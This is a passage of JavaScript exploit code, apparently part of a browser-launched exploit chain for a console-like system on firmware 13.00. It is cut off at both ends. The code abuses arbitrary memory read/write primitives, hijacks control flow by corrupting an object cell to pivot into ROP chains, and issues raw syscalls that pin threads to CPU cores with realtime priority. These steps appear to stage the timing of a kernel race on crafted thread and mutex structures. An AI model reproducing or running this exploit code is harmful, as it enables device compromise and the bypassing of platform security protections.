const gate = pauseStaticGate();
if (!gate.passed)
return { proof: PROOF, passed: false,
stage: gate.stage, gate: gate };
const thread = alloc(0x200), mutex = alloc(0x80);
const badTs = alloc(0x10), directRc = alloc(8);
const doneWord = alloc(8);
thread.u8.fill(0); mutex.u8.fill(0);
badTs.u8.fill(0); directRc.u8.fill(0xff);
doneWord.u8.fill(0);
thread.dv.setUint32(0, 0x13520001, true);
put(thread.dv, 0x1a8, thread.addr.add32(0x180));
put(thread.dv, 0x1b8, thread.addr.add32(0x188));
mutex.dv.setUint32(0x00, 1, true);
mutex.dv.setUint32(0x04, 0, true);
put(mutex.dv, 0x28, new int64(0, 0));
mutex.dv.setUint32(0x34, count >>> 0, true);
mutex.dv.setUint32(0x38, 0, true);
mutex.dv.setUint32(0x3c, 0, true);
put(mutex.dv, 0x40, new int64(0, 0));
put(mutex.dv, 0x48, new int64(0, 0));
put(badTs.dv, 0x00, new int64(0, 0));
put(badTs.dv, 0x08, new int64(1000000000, 0));
const records = [
{ tag: "thread", rec: thread },
{ tag: "mutex", rec: mutex },
{ tag: "timespec", rec: badTs }
];
const snapshot = records.map(function (x) {
return { tag: x.tag, rec: x.rec,
bytes: Array.prototype.slice.call(x.rec.u8) };
});
const firstDiff = function () {
for (let i = 0; i < snapshot.length; i++) {
const s = snapshot[i];
for (let j = 0; j < s.bytes.length; j++) {
if (s.rec.u8[j] !== s.bytes[j])
return { arena: s.tag, offset: j,
before: s.bytes[j], after: s.rec.u8[j] };
}
}
return null;
};
const waitTask = async function (task, ms) {
let done = false, value = null;
await Promise.race([
Promise.resolve(task).then(function (v) {
done = true; value = v;
}, function (e) {
done = true; value = { error: String(e) };
}),
new Promise(function (resolve) {
setTimeout(resolve, ms);
})
]);
return { done: done, value: value };
};
const ctx = makeCtx("hrt-worker-pause-path", 0x4000);
if (!ctx)
return { proof: PROOF, passed: false,
stage: "context" };
const b = chain(ctx)
.args([thread.addr, mutex.addr, badTs.addr, 0])
.call(gate.target).saveRax(directRc.addr)
.store(doneWord.addr, 1);
const d = b.end();
layout(ctx, d.insts, d.targetIdx);
let result = null, taskKnownDone = false;
hrtWorkerPausePathActive = true;
mark("HRT-WORKER-PAUSE", "before-call n=" + count);
try {
const task = rpc("fire", ctx.S.low, ctx.S.hi);
result = await waitTask(task, 1000);
if (!result.done) result = await waitTask(task, 2200);
taskKnownDone = result.done;
if (!result.done) {
hrtWorkerPauseUnknown = true;
mark("HRT-WORKER-PAUSE",
"after-call done=false reload-required");
return { proof: PROOF, firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true,
schedulingMutated: false, passed: false,
stage: "worker-task-unknown", count: count,
taskKnownDone: false,
pageReloadRequired: true,
powerCycleRequired: false };
}
const lo = directRc.dv.getUint32(0, true) >>> 0;
const hi = directRc.dv.getUint32(4, true) >>> 0;
const done = (p.read4(doneWord.addr) >>> 0) === 1;
const diff = firstDiff();
const postGate = pauseStaticGate();
const passed = result.value === true && done
&& lo === 22 && hi === 0 && !diff
&& postGate.passed;
const stage = result.value !== true ? "worker-rpc-result"
: (!done ? "done-word"
: (lo !== 22 || hi !== 0 ? "direct-return"
: (diff ? "buffer-mutated"
: (!postGate.passed ? "postflight-gate" : null))));
mark("HRT-WORKER-PAUSE", "after-call done=true rc="
+ lo + ":" + hi + " unchanged=" + (!diff));
return { proof: PROOF, firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true,
schedulingMutated: false, passed: passed,
stage: stage, count: count, taskKnownDone: true,
rpcResult: result.value, doneWord: done,
directReturn: { lo: lo, hi: hi },
buffersUnchanged: !diff, firstDiff: diff,
preflightGate: gate, postflightGate: postGate,
pageReloadRequired: false,
powerCycleRequired: false };
} catch (e) {
if (!taskKnownDone) hrtWorkerPauseUnknown = true;
mark("HRT-WORKER-PAUSE",
"after-call exception reload-required");
return { proof: PROOF, firmware: key,
destructiveWorkAttempted: false,
noHrtObject: true, noSignal: true,
schedulingMutated: false, passed: false,
stage: "exception",
error: (e && e.message) ? e.message : String(e),
count: count, taskKnownDone: taskKnownDone,
pageReloadRequired: !taskKnownDone,
powerCycleRequired: false };
} finally {
hrtWorkerPausePathActive = false;
}
};
const hrtMainPauseCompositionProof = function (preCount,
postCount,
thirdCount) {
const PROOF = "HRT-MAIN-PAUSE-COMPOSITION-SAFE";
const MAX_COUNT = 30000;
preCount = preCount === undefined ? 0 : (preCount | 0);
postCount = postCount === undefined ? 0 : (postCount | 0);
const hasThird = thirdCount !== undefined
&& thirdCount !== null;
thirdCount = hasThird ? (thirdCount | 0) : 0;
if (key !== "13.00")
return { proof: PROOF, passed: false,
stage: "fw13.00-only", firmware: key };
if (preCount < 0 || preCount > MAX_COUNT
|| postCount < 0 || postCount > MAX_COUNT
|| thirdCount < 0 || thirdCount > MAX_COUNT)
return { proof: PROOF, passed: false,
stage: "arguments", preCount: preCount,
postCount: postCount, thirdCount: thirdCount,
maxCount: MAX_COUNT };
if (hrtWorkerPausePathActive || hrtWorkerPauseUnknown
|| hrtPinnedPhaseActive || hrtA4TransactionActive)
return { proof: PROOF, passed: false,
stage: "timing-transaction-active",
pageReloadRequired: hrtWorkerPauseUnknown };
const gate = pauseStaticGate();
if (!gate.passed)
return { proof: PROOF, passed: false,
stage: gate.stage, gate: gate };
const makeArena = function (n) {
const thread = alloc(0x200), mutex = alloc(0x80);
const badTs = alloc(0x10);
thread.u8.fill(0); mutex.u8.fill(0); badTs.u8.fill(0);
thread.dv.setUint32(0, 0x13520001, true);
put(thread.dv, 0x1a8, thread.addr.add32(0x180));
put(thread.dv, 0x1b8, thread.addr.add32(0x188));
mutex.dv.setUint32(0x00, 1, true);
mutex.dv.setUint32(0x04, 0, true);
put(mutex.dv, 0x28, new int64(0, 0));
mutex.dv.setUint32(0x34, n >>> 0, true);
mutex.dv.setUint32(0x38, 0, true);
mutex.dv.setUint32(0x3c, 0, true);
put(mutex.dv, 0x40, new int64(0, 0));
put(mutex.dv, 0x48, new int64(0, 0));
put(badTs.dv, 0x00, new int64(0, 0));
put(badTs.dv, 0x08, new int64(1000000000, 0));
return { thread: thread, mutex: mutex, badTs: badTs };
};
const pre = makeArena(preCount), post = makeArena(postCount);
const third = hasThird ? makeArena(thirdCount) : null;
const records = [pre.thread, pre.mutex, pre.badTs,
post.thread, post.mutex, post.badTs];
if (third)
records.push(third.thread, third.mutex, third.badTs);
const snapshots = records.map(function (rec) {
return Array.prototype.slice.call(rec.u8);
});
const firstDiff = function () {
for (let i = 0; i < records.length; i++)
for (let j = 0; j < snapshots[i].length; j++)
if (records[i].u8[j] !== snapshots[i][j])
return { record: i, offset: j,
before: snapshots[i][j],
after: records[i].u8[j] };
return null;
};
const preRc = alloc(8), postRc = alloc(8);
const thirdRc = hasThird ? alloc(8) : null;
const doneWord = alloc(8);
preRc.u8.fill(0xff); postRc.u8.fill(0xff);
if (thirdRc) thirdRc.u8.fill(0xff);
doneWord.u8.fill(0);
const ctx = makeCtx("hrt-main-pause-composition", 0x4000);
if (!ctx)
return { proof: PROOF, passed: false, stage: "context" };
let b = chain(ctx)
.args([pre.thread.addr, pre.mutex.addr, pre.badTs.addr, 0])
.call(gate.target).saveRax(preRc.addr)
.args([post.thread.addr, post.mutex.addr,
post.badTs.addr, 0])
.call(gate.target).saveRax(postRc.addr);
if (third)
b = b.args([third.thread.addr, third.mutex.addr,
third.badTs.addr, 0])
.call(gate.target).saveRax(thirdRc.addr);
b = b.store(doneWord.addr, 1);
const d = b.end();
mark("HRT-MAIN-PAUSE-COMPOSE", "before-call pre="
+ preCount + " post=" + postCount
+ (hasThird ? " third=" + thirdCount : ""));
try {
fireCtx(ctx, d.insts, d.targetIdx);
} catch (e) {
mark("HRT-MAIN-PAUSE-COMPOSE", "exception");
return { proof: PROOF, firmware: key, passed: false,
stage: "exception",
error: (e && e.message) ? e.message : String(e),
destructiveWorkAttempted: false, noHrtObject: true,
noSignal: true, schedulingMutated: false,
pageReloadRequired: true, powerCycleRequired: false };
}
const preLo = preRc.dv.getUint32(0, true) >>> 0;
const preHi = preRc.dv.getUint32(4, true) >>> 0;
const postLo = postRc.dv.getUint32(0, true) >>> 0;
const postHi = postRc.dv.getUint32(4, true) >>> 0;
const thirdLo = thirdRc
? thirdRc.dv.getUint32(0, true) >>> 0 : null;
const thirdHi = thirdRc
? thirdRc.dv.getUint32(4, true) >>> 0 : null;
const done = (p.read4(doneWord.addr) >>> 0) === 1;
const diff = firstDiff();
const postGate = pauseStaticGate();
const passed = preLo === 22 && preHi === 0
&& postLo === 22 && postHi === 0 && done
&& (!thirdRc || (thirdLo === 22 && thirdHi === 0))
&& !diff && postGate.passed;
mark("HRT-MAIN-PAUSE-COMPOSE", "after-call preRc="
+ preLo + ":" + preHi + " postRc=" + postLo + ":"
+ postHi + (thirdRc ? " thirdRc=" + thirdLo + ":"
+ thirdHi : "") + " unchanged=" + (!diff));
return { proof: PROOF, firmware: key,
destructiveWorkAttempted: false, noHrtObject: true,
noSignal: true, schedulingMutated: false,
passed: passed, stage: passed ? null : "postcondition",
preCount: preCount, postCount: postCount,
thirdCount: hasThird ? thirdCount : null,
preReturn: { lo: preLo, hi: preHi },
postReturn: { lo: postLo, hi: postHi },
thirdReturn: thirdRc
? { lo: thirdLo, hi: thirdHi } : null,
doneWord: done, buffersUnchanged: !diff,
firstDiff: diff, preflightGate: gate,
postflightGate: postGate, pageReloadRequired: false,
powerCycleRequired: false };
};
const hrtPinnedPausePhaseProof = async function (totalCount,
postCount,
workerCount,
trials,
affinityOnly,
nativeRealtime) {
const PAUSE_PHASE_VERSION = "split-pause-v2-relayout";
affinityOnly = affinityOnly === true;
nativeRealtime = nativeRealtime === true;
if (nativeRealtime) affinityOnly = false;
const PROOF = nativeRealtime
? "HRT-NATIVE-REALTIME-PAUSE-PHASE-SAFE"
: (affinityOnly ? "HRT-AFFINITY-PAUSE-PHASE-SAFE"
: "HRT-PINNED-PAUSE-PHASE-SAFE");
const CLOCK_MONOTONIC = 4;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const MAIN_CORE = 6, WORKER_CORE = 7, MAX_COUNT = 30000;
const WORKER_WAIT_TIMEOUT_MS = 100;
const WORKER_READY_TIMEOUT_MS = 20;
const TARGET_DELTA_NS = 7000;
totalCount = totalCount === undefined ? 12968
: (totalCount | 0);
postCount = postCount === undefined ? 540 : (postCount | 0);
workerCount = workerCount === undefined ? 256
: (workerCount | 0);
trials = trials === undefined
? ((affinityOnly || nativeRealtime) ? 1 : 9)
: (trials | 0);
const preCount = totalCount - postCount;
if (key !== "13.00")
return { proof: PROOF, passed: false,
readyForRisk: false,
stage: "fw13.00-only", firmware: key };
if (hrtPinnedPhaseActive || hrtA4TransactionActive
|| hrtWorkerPausePathActive || hrtWorkerPauseUnknown)
return { proof: PROOF, passed: false,
readyForRisk: false,
stage: hrtWorkerPauseUnknown
? "worker-state-unknown" : "already-running",
pageReloadRequired: hrtWorkerPauseUnknown };
if (hrtDeferredState || hrtDeferredKqs.length)
return { proof: PROOF, passed: false,
readyForRisk: false,
stage: "deferred-state-present",
powerCycleRequired: true };
if (!workerWired || !rpc || !G.POP_R9_RET)
return { proof: PROOF, passed: false,
readyForRisk: false,
stage: "worker-or-gadget" };
if (totalCount < 1 || totalCount > MAX_COUNT
|| postCount < 0 || postCount > totalCount
|| workerCount < 0 || workerCount > MAX_COUNT
|| ((affinityOnly || nativeRealtime)
? trials !== 1
: (trials !== 2 && trials !== 9)))
return { proof: PROOF, passed: false,
readyForRisk: false, stage: "arguments",
totalCount: totalCount, postCount: postCount,
workerCount: workerCount, trials: trials,
affinityOnly: affinityOnly,
nativeRealtime: nativeRealtime,
requiredTrials: (affinityOnly || nativeRealtime)
? 1 : "2-or-9" };
hrtVerifiedPhase = null;
const staticGate = pauseStaticGate();
if (!staticGate.passed)
return { proof: PROOF, passed: false,
readyForRisk: false, stage: staticGate.stage,
gate: staticGate };
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const bytesHex = function (a, n) {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
};
const readI32 = function (a) {
try { return a.dv.getInt32(0, true); }
catch (_) { return -999; }
};
const readU32Hi = function (a) {
try {
return [a.dv.getUint32(0, true) >>> 0,
a.dv.getUint32(4, true) >>> 0];
} catch (_) { return [0xffffffff, 0xffffffff]; }
};
const direct22 = function (a) {
const q = readU32Hi(a);
return q[0] === 22 && q[1] === 0;
};
const readNs = function (a) {
try {
const lo = a.dv.getUint32(0, true) >>> 0;
const hi = a.dv.getInt32(4, true);
const ns = a.dv.getUint32(8, true) >>> 0;
if (hi < 0 || ns >= 1000000000) return NaN;
return (hi * 4294967296 + lo) * 1000000000 + ns;
} catch (_) { return NaN; }
};
const invoke = function (fn) {
try { return { returned: true, rc: fn() | 0 }; }
catch (e) {
return { returned: false, rc: -999,
error: (e && e.message)
? e.message : String(e) };
}
};
const waitTask = async function (task, ms) {
let done = false, value = null;
await Promise.race([
Promise.resolve(task).then(function (v) {
done = true; value = v;
}, function (e) {
done = true; value = { error: String(e) };
}),
new Promise(function (resolve) {
setTimeout(resolve, ms);
})
]);
return { done: done, value: value };
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
const makeArena = function (tag) {
return { tag: tag, thread: alloc(0x200),
mutex: alloc(0x80), badTs: alloc(0x10) };
};
const preArena = makeArena("main-pre");
const postArena = makeArena("main-post");
const workerArena = makeArena("worker");
const arenas = [preArena, postArena, workerArena];
const initArena = function (a, n) {
a.thread.u8.fill(0); a.mutex.u8.fill(0);
a.badTs.u8.fill(0);
a.thread.dv.setUint32(0, 0x13520001, true);
put(a.thread.dv, 0x1a8, a.thread.addr.add32(0x180));
put(a.thread.dv, 0x1b8, a.thread.addr.add32(0x188));
a.mutex.dv.setUint32(0x00, 1, true);
a.mutex.dv.setUint32(0x04, 0, true);
put(a.mutex.dv, 0x28, new int64(0, 0));
a.mutex.dv.setUint32(0x34, n >>> 0, true);
a.mutex.dv.setUint32(0x38, 0, true);
a.mutex.dv.setUint32(0x3c, 0, true);
put(a.mutex.dv, 0x40, new int64(0, 0));
put(a.mutex.dv, 0x48, new int64(0, 0));
put(a.badTs.dv, 0x00, new int64(0, 0));
put(a.badTs.dv, 0x08, new int64(1000000000, 0));
};
const initArenas = function () {
initArena(preArena, preCount);
initArena(postArena, postCount);
initArena(workerArena, workerCount);
};
const snapshotArenas = function () {
const out = [];
for (let i = 0; i < arenas.length; i++) {
const a = arenas[i];
out.push({ tag: a.tag + ".thread", rec: a.thread,
bytes: Array.prototype.slice.call(a.thread.u8) });
out.push({ tag: a.tag + ".mutex", rec: a.mutex,
bytes: Array.prototype.slice.call(a.mutex.u8) });
out.push({ tag: a.tag + ".timespec", rec: a.badTs,
bytes: Array.prototype.slice.call(a.badTs.u8) });
}
return out;
};
const firstArenaDiff = function (snap) {
for (let i = 0; i < snap.length; i++) {
const s = snap[i];
for (let j = 0; j < s.bytes.length; j++) {
if (s.rec.u8[j] !== s.bytes[j])
return { arena: s.tag, offset: j,
before: s.bytes[j], after: s.rec.u8[j] };
}
}
return null;
};
initArenas();
const preflightSnapshot = snapshotArenas();
const preflightRc = [alloc(8), alloc(8), alloc(8)];
preflightRc.forEach(function (a) { a.u8.fill(0xff); });
const preflightCtx = makeCtx("hrt-pause-phase-preflight",
0x4000);
if (!preflightCtx)
return { proof: PROOF, passed: false,
readyForRisk: false, stage: "preflight-context" };
let pfb = chain(preflightCtx);
for (let i = 0; i < arenas.length; i++) {
const a = arenas[i];
pfb = pfb.args([a.thread.addr, a.mutex.addr,
a.badTs.addr, 0])
.call(staticGate.target).saveRax(preflightRc[i].addr);
}
const pfd = pfb.end();
try {
layout(preflightCtx, pfd.insts, pfd.targetIdx);
triggerPrepared(preflightCtx);
} catch (e) {
return { proof: PROOF, passed: false,
readyForRisk: false, stage: "preflight-exception",
error: (e && e.message)
? e.message : String(e) };
}
const preflightDiff = firstArenaDiff(preflightSnapshot);
const preflightPassed = preflightRc.every(direct22)
&& !preflightDiff;
if (!preflightPassed)
return { proof: PROOF, passed: false,
readyForRisk: false, stage: "preflight-path",
directReturns: preflightRc.map(readU32Hi),
firstDiff: preflightDiff, gate: staticGate };
const mainSavedMask = alloc(0x10), mainOneMask = alloc(0x10);
const mainCheckMask = alloc(0x10);
const mainSavedPrio = alloc(8), mainWorkPrio = alloc(8);
const mainCheckPrio = alloc(8);
const workerSavedMask = alloc(0x10);
const workerOneMask = alloc(0x10);
const workerCheckMask = alloc(0x10);
const workerSavedPrio = alloc(8), workerWorkPrio = alloc(8);
const workerCheckPrio = alloc(8);
const workerReadRc = alloc(8), workerReadPrioRc = alloc(8);
const workerPinRc = alloc(8), workerPinPrioRc = alloc(8);
const workerPinCheckRc = alloc(8);
const workerPinPrioCheckRc = alloc(8);
const workerRestoreRc = alloc(8);
const workerRestorePrioRc = alloc(8);
const workerRestoreCheckRc = alloc(8);
const workerRestorePrioCheckRc = alloc(8);
const workerReadDone = alloc(8), workerPinDone = alloc(8);
const workerRestoreDone = alloc(8);
const go = alloc(8), ready = alloc(8);
const workerDoneWord = alloc(8), sink = alloc(8);
const mainT1 = alloc(0x10), mainT2 = alloc(0x10);
const workerT0 = alloc(0x10), workerT1 = alloc(0x10);
const mainClockRc = [alloc(8), alloc(8)];
const workerClockRc = [alloc(8), alloc(8)];
const mainPauseRc = [alloc(8), alloc(8)];
const workerPauseRc = alloc(8);
const nativeAffRc = alloc(8), nativePrioRc = alloc(8);
const mainSetAffRc = alloc(8), mainSetPrioRc = alloc(8);
const mainNativeCheckRc = alloc(8);
const mainNativePrioCheckRc = alloc(8);
const schedBuffers = [mainSavedMask, mainOneMask,
mainCheckMask, mainSavedPrio, mainWorkPrio,
mainCheckPrio, workerSavedMask, workerOneMask,
workerCheckMask, workerSavedPrio, workerWorkPrio,
workerCheckPrio, workerReadRc, workerReadPrioRc,
workerPinRc, workerPinPrioRc, workerPinCheckRc,
workerPinPrioCheckRc, workerRestoreRc,
workerRestorePrioRc, workerRestoreCheckRc,
workerRestorePrioCheckRc, workerReadDone,
workerPinDone, workerRestoreDone, go, ready,
workerDoneWord, sink, mainT1, mainT2, workerT0,
workerT1, workerPauseRc, nativeAffRc, nativePrioRc,
mainSetAffRc, mainSetPrioRc, mainNativeCheckRc,
mainNativePrioCheckRc]
.concat(mainClockRc, workerClockRc, mainPauseRc);
schedBuffers.forEach(function (a) { a.u8.fill(0); });
const sentinel = function (a) {
a.u8.fill(0xff);
};
const getAffinity = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const verifyMain = function (mask, prio) {
const ar = getAffinity(mainCheckMask);
const pr = getPriority(mainCheckPrio);
return { affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(mainCheckMask, mask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(mainCheckPrio, prio, 4),
mask: bytesHex(mainCheckMask, 16),
rtprio: bytesHex(mainCheckPrio, 4) };
};
let stage = null, operationError = null;
let mainSavedValid = false, mainSchedulingRestored = false;
let mainRestoreAffinity = null, mainRestorePriority = null;
let mainRestoredReadback = null;
let workerSavedValid = false, workerPinDispatched = false;
let workerPinned = false, workerSchedulingRestored = false;
let workerReadResult = null, workerPinResult = null;
let workerRestoreResult = null, currentSync = null;
let workerTaskKnownDone = true;
let workerReadCtx = null, workerPinCtx = null;
let workerRestoreCtx = null, phaseWorkerCtx = null;
let phaseMainCtx = null;
const samples = [];
hrtPinnedPhaseActive = true;
hrtA4TransactionActive = true;
try {
const ma = getAffinity(mainSavedMask);
const mp = getPriority(mainSavedPrio);
mainSavedValid = ma.rc === 0 && mp.rc === 0;
if (!mainSavedValid) {
stage = "save-main-scheduling"; throw new Error(stage);
}
if (!(mainSavedMask.u8[MAIN_CORE >> 3]
& (1 << (MAIN_CORE & 7)))) {
stage = "main-core6-not-allowed";
throw new Error(stage);
}
mainOneMask.u8[MAIN_CORE >> 3]
= 1 << (MAIN_CORE & 7);
mainWorkPrio.dv.setUint16(0, RTP_PRIO_REALTIME, true);
mainWorkPrio.dv.setUint16(2, RTP, true);
workerWorkPrio.dv.setUint16(0, RTP_PRIO_REALTIME, true);
workerWorkPrio.dv.setUint16(2, RTP, true);
workerReadCtx = makeCtx("hrt-pause-worker-read", 0x4000);
if (!workerReadCtx) throw new Error("worker-read-context");
let rb = chain(workerReadCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerReadRc.addr)
.args([RTP_LOOKUP, 0, workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerReadPrioRc.addr)
.store(workerReadDone.addr, 1).end();
layout(workerReadCtx, rb.insts, rb.targetIdx);
const workerReadTask = rpc("fire",
workerReadCtx.S.low, workerReadCtx.S.hi);
workerReadResult = await waitTask(workerReadTask, 1000);
if (!workerReadResult.done)
workerReadResult = await waitTask(workerReadTask,
2200);
workerTaskKnownDone = workerReadResult.done;
if (nativeRealtime && !workerReadResult.done)
hrtWorkerPauseUnknown = true;
workerSavedValid = workerReadResult.done
&& (p.read4(workerReadDone.addr) >>> 0) === 1
&& readI32(workerReadRc) === 0
&& readI32(workerReadPrioRc) === 0;
if (!workerSavedValid) {
stage = "read-worker-scheduling";
throw new Error(stage);
}
if (!(workerSavedMask.u8[WORKER_CORE >> 3]
& (1 << (WORKER_CORE & 7)))) {
stage = "worker-core7-not-allowed";
throw new Error(stage);
}
workerOneMask.u8[WORKER_CORE >> 3]
= 1 << (WORKER_CORE & 7);
workerPinCtx = makeCtx("hrt-pause-worker-pin", 0x4000);
workerRestoreCtx = makeCtx("hrt-pause-worker-restore",
0x4000);
if (!workerPinCtx || !workerRestoreCtx)
throw new Error("worker-scheduling-context");
let pb = chain(workerPinCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerOneMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(workerPinRc.addr);
if (!affinityOnly)
pb = pb.args([RTP_SET, 0, workerWorkPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerPinPrioRc.addr);
pb = pb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerCheckMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerPinCheckRc.addr)
.args([RTP_LOOKUP, 0, workerCheckPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerPinPrioCheckRc.addr)
.store(workerPinDone.addr, 1).end();
layout(workerPinCtx, pb.insts, pb.targetIdx);
let xb = chain(workerRestoreCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(workerRestoreRc.addr);
if (!affinityOnly)
xb = xb.args([RTP_SET, 0, workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerRestorePrioRc.addr);
xb = xb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerCheckMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerRestoreCheckRc.addr)
.args([RTP_LOOKUP, 0, workerCheckPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerRestorePrioCheckRc.addr)
.store(workerRestoreDone.addr, 1).end();
layout(workerRestoreCtx, xb.insts, xb.targetIdx);
if (nativeRealtime) {
workerPinned = true;
} else {
workerPinDispatched = true;
workerTaskKnownDone = false;
const workerPinTask = rpc("fire",
workerPinCtx.S.low, workerPinCtx.S.hi);
workerPinResult = await waitTask(workerPinTask, 1000);
if (!workerPinResult.done)
workerPinResult = await waitTask(workerPinTask,
2200);
workerTaskKnownDone = workerPinResult.done;
workerPinned = workerPinResult.done
&& (p.read4(workerPinDone.addr) >>> 0) === 1
&& readI32(workerPinRc) === 0
&& (affinityOnly
|| readI32(workerPinPrioRc) === 0)
&& readI32(workerPinCheckRc) === 0
&& readI32(workerPinPrioCheckRc) === 0
&& bytesEqual(workerCheckMask,
workerOneMask, 16)
&& bytesEqual(workerCheckPrio, affinityOnly
? workerSavedPrio : workerWorkPrio, 4);
if (!workerPinned) {
stage = "pin-worker-scheduling";
throw new Error(stage);
}
}
phaseWorkerCtx = makeCtx("hrt-pause-phase-worker", 0x4000);
phaseMainCtx = makeCtx("hrt-pause-phase-main", 0x4000);
if (!phaseWorkerCtx || !phaseMainCtx)
throw new Error("phase-context");
let wb = chain(phaseWorkerCtx);
if (nativeRealtime)
wb = wb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID,
CURRENT_TID, 0x10,
workerOneMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(workerPinRc.addr)
.args([RTP_SET, 0, workerWorkPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerPinPrioRc.addr);
wb = wb.args([CLOCK_MONOTONIC, workerT0.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(workerClockRc[0].addr)
.args([workerArena.thread.addr,
workerArena.mutex.addr,
workerArena.badTs.addr, 0])
.call(staticGate.target)
.saveRax(workerPauseRc.addr)
.args([CLOCK_MONOTONIC, workerT1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(workerClockRc[1].addr);
if (affinityOnly || nativeRealtime) {
wb = wb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID,
CURRENT_TID, 0x10,
workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(workerRestoreRc.addr);
if (nativeRealtime)
wb = wb.args([RTP_SET, 0,
workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerRestorePrioRc.addr);
wb = wb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID,
CURRENT_TID, 0x10,
workerCheckMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerRestoreCheckRc.addr)
.args([RTP_LOOKUP, 0, workerCheckPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerRestorePrioCheckRc.addr)
.store(workerRestoreDone.addr, 1);
}
wb = wb.store(workerDoneWord.addr, 1);
const wd = wb.end();
layout(phaseWorkerCtx, wd.insts, wd.targetIdx);
let mb = chain(phaseMainCtx);
if (nativeRealtime)
mb = mb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID,
CURRENT_TID, 0x10,
mainOneMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(mainSetAffRc.addr)
.args([RTP_SET, 0, mainWorkPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(mainSetPrioRc.addr);
mb = mb.args([CLOCK_MONOTONIC, mainT1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(mainClockRc[0].addr)
.args([preArena.thread.addr, preArena.mutex.addr,
preArena.badTs.addr, 0])
.call(staticGate.target)
.saveRax(mainPauseRc[0].addr)
.store(go.addr, 1).store(sink.addr, 0)
.args([postArena.thread.addr, postArena.mutex.addr,
postArena.badTs.addr, 0])
.call(staticGate.target)
.saveRax(mainPauseRc[1].addr)
.args([CLOCK_MONOTONIC, mainT2.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(mainClockRc[1].addr)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, mainSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_setaffinity))
.saveRax(nativeAffRc.addr);
if (!affinityOnly)
mb = mb.args([RTP_SET, 0, mainSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(nativePrioRc.addr);
if (nativeRealtime)
mb = mb.args([CPU_LEVEL_WHICH, CPU_WHICH_TID,
CURRENT_TID, 0x10,
mainCheckMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(mainNativeCheckRc.addr)
.args([RTP_LOOKUP, 0, mainCheckPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(mainNativePrioCheckRc.addr);
const md = mb.end();
layout(phaseMainCtx, md.insts, md.targetIdx);
for (let trial = 0; trial < trials; trial++) {
if (trial > 0 && (currentSync !== null
|| !workerTaskKnownDone
|| !mainSchedulingRestored
|| !workerPinned
|| ((affinityOnly || nativeRealtime)
&& !workerSchedulingRestored))) {
stage = "prior-trial-not-quiescent-" + trial;
throw new Error(stage);
}
layout(phaseWorkerCtx, wd.insts, wd.targetIdx);
layout(phaseMainCtx, md.insts, md.targetIdx);
mainSchedulingRestored = false;
if (affinityOnly || nativeRealtime)
workerSchedulingRestored = false;
